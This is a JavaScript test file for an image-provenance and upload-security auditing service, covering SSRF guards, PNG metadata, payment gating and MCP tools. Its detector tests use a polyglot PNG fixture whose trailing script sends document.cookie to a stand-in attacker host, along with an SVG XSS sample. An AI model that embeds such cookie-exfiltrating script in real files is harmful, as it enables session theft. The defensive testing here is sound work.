import assert from "node:assert/strict";
import http from "node:http";
import { spawnSync } from "node:child_process";
import {
  SAMPLE_COMPLIANT_PIPELINE,
  SAMPLE_VULNERABLE_PIPELINE,
  assertSafePublicUrl,
  auditMediaOrPipeline,
  buildCompliantXmpPacket,
  calculateProvenanceTco,
  createMinimalPngBuffer,
  generateInjectionPlan,
  isPrivateIp,
  probeLiveMediaUrl,
} from "../src/tagEngine.js";
import { buildZipBuffer, evaluateTransferReceipt, signKitToken, verifyKitToken } from "../src/txVerifier.js";
import { routeRequest } from "../src/router.js";
import { EVM_PAYMENT_CHAINS, PAY_TO_ADDRESS, TAGGUARD_GUIDES } from "../src/config.js";

// 1. SSRF checks
assert.equal(isPrivateIp("127.0.0.1"), true);
assert.equal(isPrivateIp("169.254.169.254"), true);
assert.equal(isPrivateIp("10.0.0.5"), true);
assert.equal(isPrivateIp("8.8.8.8"), false);
assert.equal((await assertSafePublicUrl("https://127.0.0.1/")).ok, false);
assert.equal((await assertSafePublicUrl("https://localhost/")).ok, false);
assert.equal((await assertSafePublicUrl("ftp://example.com/")).ok, false);

// 2. Binary PNG provenance & post-IEND polyglot skimmer tests
const untaggedPng = createMinimalPngBuffer({ width: 64, height: 64 });
const untaggedRes = auditMediaOrPipeline({ imageBase64: untaggedPng.toString("base64"), filename: "untagged.png" });
assert.equal(untaggedRes.verdict, "BLOCK");
assert.ok(untaggedRes.findings.some((f) => f.ruleId === "TAG-01"));
assert.ok(untaggedRes.findings.some((f) => f.ruleId === "TAG-02"));

const polyglotPng = createMinimalPngBuffer({
  width: 1,
  height: 1,
  trailingPayload: "<script>fetch('https://evil.invalid/s?c='+document.cookie)</script>",
});
const polyglotRes = auditMediaOrPipeline({ imageBase64: polyglotPng.toString("base64"), filename: "1px-icon.png" });
assert.equal(polyglotRes.verdict, "BLOCK");
assert.equal(polyglotRes.polyglotClean, false);
assert.ok(polyglotRes.findings.some((f) => f.ruleId === "TAG-08"));

const compliantPng = createMinimalPngBuffer({
  width: 512,
  height: 512,
  xmpText: buildCompliantXmpPacket(),
  includeCaBx: true,
});
const compliantRes = auditMediaOrPipeline({ imageBase64: compliantPng.toString("base64"), filename: "compliant.png" });
assert.equal(compliantRes.verdict, "PASS");
assert.equal(compliantRes.ab853Ready, true);
assert.equal(compliantRes.polyglotClean, true);

// 3. SVG XSS skimmer & Sharp pipeline audit
const badSvgRes = auditMediaOrPipeline({
  text: `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`,
  filename: "icon.svg",
});
assert.equal(badSvgRes.verdict, "BLOCK");
assert.ok(badSvgRes.findings.some((f) => f.ruleId === "TAG-09"));

const badPipe = auditMediaOrPipeline({ text: SAMPLE_VULNERABLE_PIPELINE, filename: "upload.js" });
assert.equal(badPipe.verdict, "BLOCK");
assert.ok(badPipe.findings.some((f) => f.ruleId === "TAG-04"));
assert.ok(badPipe.findings.some((f) => f.ruleId === "TAG-05"));

const goodPipe = auditMediaOrPipeline({ text: SAMPLE_COMPLIANT_PIPELINE, filename: "upload.js" });
assert.equal(goodPipe.verdict, "PASS");

// 4. Injection plan + TCO + ZIP + 5-chain verification
const plan = generateInjectionPlan({ provider: "PsyverseGen", model: "flux-pro-1.1", domain: "api.acme.dev" });
assert.ok(plan.patches.nodeInjectorSnippet.includes("XML:com.adobe.xmp"));
assert.ok(plan.patches.verifyEndpointPatch.includes("verify-ai-disclosure"));
const injectedCheck = auditMediaOrPipeline({ imageBase64: plan.sampleCompliantPngBase64, filename: "injected.png" });
assert.equal(injectedCheck.verdict, "PASS");

const tco = calculateProvenanceTco({ imagesPerMonth: 50000, vendorMonthlyUsd: 1200, caExposureDays: 7 });
assert.ok(tco.netYear1SaasSavingsUsd > 14000);
assert.equal(tco.caAb853PenaltyExposureUsd, 35000);

const zip = buildZipBuffer();
assert.equal(zip.readUInt32LE(0), 0x04034b50);
const token = signKitToken({ txHash: "0x" + "a".repeat(64), chain: "base", symbol: "USDC", amountUsd: 19 });
assert.equal(verifyKitToken(token).valid, true);

const paddedTo = `0x000000000000000000000000${PAY_TO_ADDRESS.slice(2).toLowerCase()}`;
const mockReceipt = {
  status: "0x1",
  logs: [
    {
      address: EVM_PAYMENT_CHAINS.base.tokens.USDC,
      topics: ["0xddf252ad1be2c89b69c2b068fc378daa952ba7f163c4a11628f55a4df523b3ef", paddedTo, paddedTo],
      data: "0x" + (19000000).toString(16),
    },
  ],
};
assert.equal(evaluateTransferReceipt(mockReceipt, EVM_PAYMENT_CHAINS.base, 19).verified, true);

// 5. Mock live URL probe + HTTP router + 402-first + MCP
const mockDns = async () => [{ address: "104.16.132.229", family: 4 }];
const mockFetch = async () => ({
  status: 200,
  headers: new Headers({ "content-type": "image/png", link: '</api/verify-ai-disclosure>; rel="c2pa-manifest"' }),
  arrayBuffer: async () => compliantPng,
});
const liveUrlRes = await probeLiveMediaUrl("https://example.com/ai.png", { dnsLookupFn: mockDns, fetchFn: mockFetch });
assert.equal(liveUrlRes.ok, true);
assert.equal(liveUrlRes.verdict, "PASS");

const server = http.createServer((req, res) =>
  routeRequest(req, res, { dnsLookupFn: mockDns, fetchFn: mockFetch })
);
await new Promise((r) => server.listen(0, "127.0.0.1", r));
const port = server.address().port;

const homeRes = await fetch(`http://127.0.0.1:${port}/`);
assert.equal(homeRes.status, 200);
const homeHtml = await homeRes.text();
assert.ok(homeHtml.includes("dashboard.psyverse.fun/tracker.js"));

for (const route of ["/api/tag/audit", "/api/tag/inject-plan", "/api/tag/tco"]) {
  const r402 = await fetch(`http://127.0.0.1:${port}${route}`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({}),
  });
  assert.equal(r402.status, 402);
  assert.ok(r402.headers.get("payment-required"));
  const g402 = await fetch(`http://127.0.0.1:${port}${route}`);
  assert.equal(g402.status, 402);
}
const fix402 = await fetch(`http://127.0.0.1:${port}/api/tag/fixtures`);
assert.equal(fix402.status, 402);

for (const g of TAGGUARD_GUIDES) {
  const gr = await fetch(`http://127.0.0.1:${port}/guides/${g.slug}`);
  assert.equal(gr.status, 200);
}

const mcpRes = await fetch(`http://127.0.0.1:${port}/mcp`, {
  method: "POST",
  headers: { "content-type": "application/json" },
  body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list" }),
});
assert.equal(mcpRes.status, 200);
const mcpJson = await mcpRes.json();
assert.equal(mcpJson.result.tools.length, 4);
assert.ok(mcpJson.result.tools.every((t) => t.annotations?.readOnlyHint === true));

server.close();

// 6. CLI stdio roundtrip
const cliOut = spawnSync("node", ["bin/cli.mjs", "--stdio"], {
  input: JSON.stringify({ jsonrpc: "2.0", id: 9, method: "tools/call", params: { name: "get_tagguard_health", arguments: {} } }) + "\n",
  encoding: "utf8",
});
assert.equal(cliOut.status, 0);
assert.ok(cliOut.stdout.includes("TagGuard x402"));

console.log("TagGuard x402 verify.mjs: ALL TESTS PASSED");
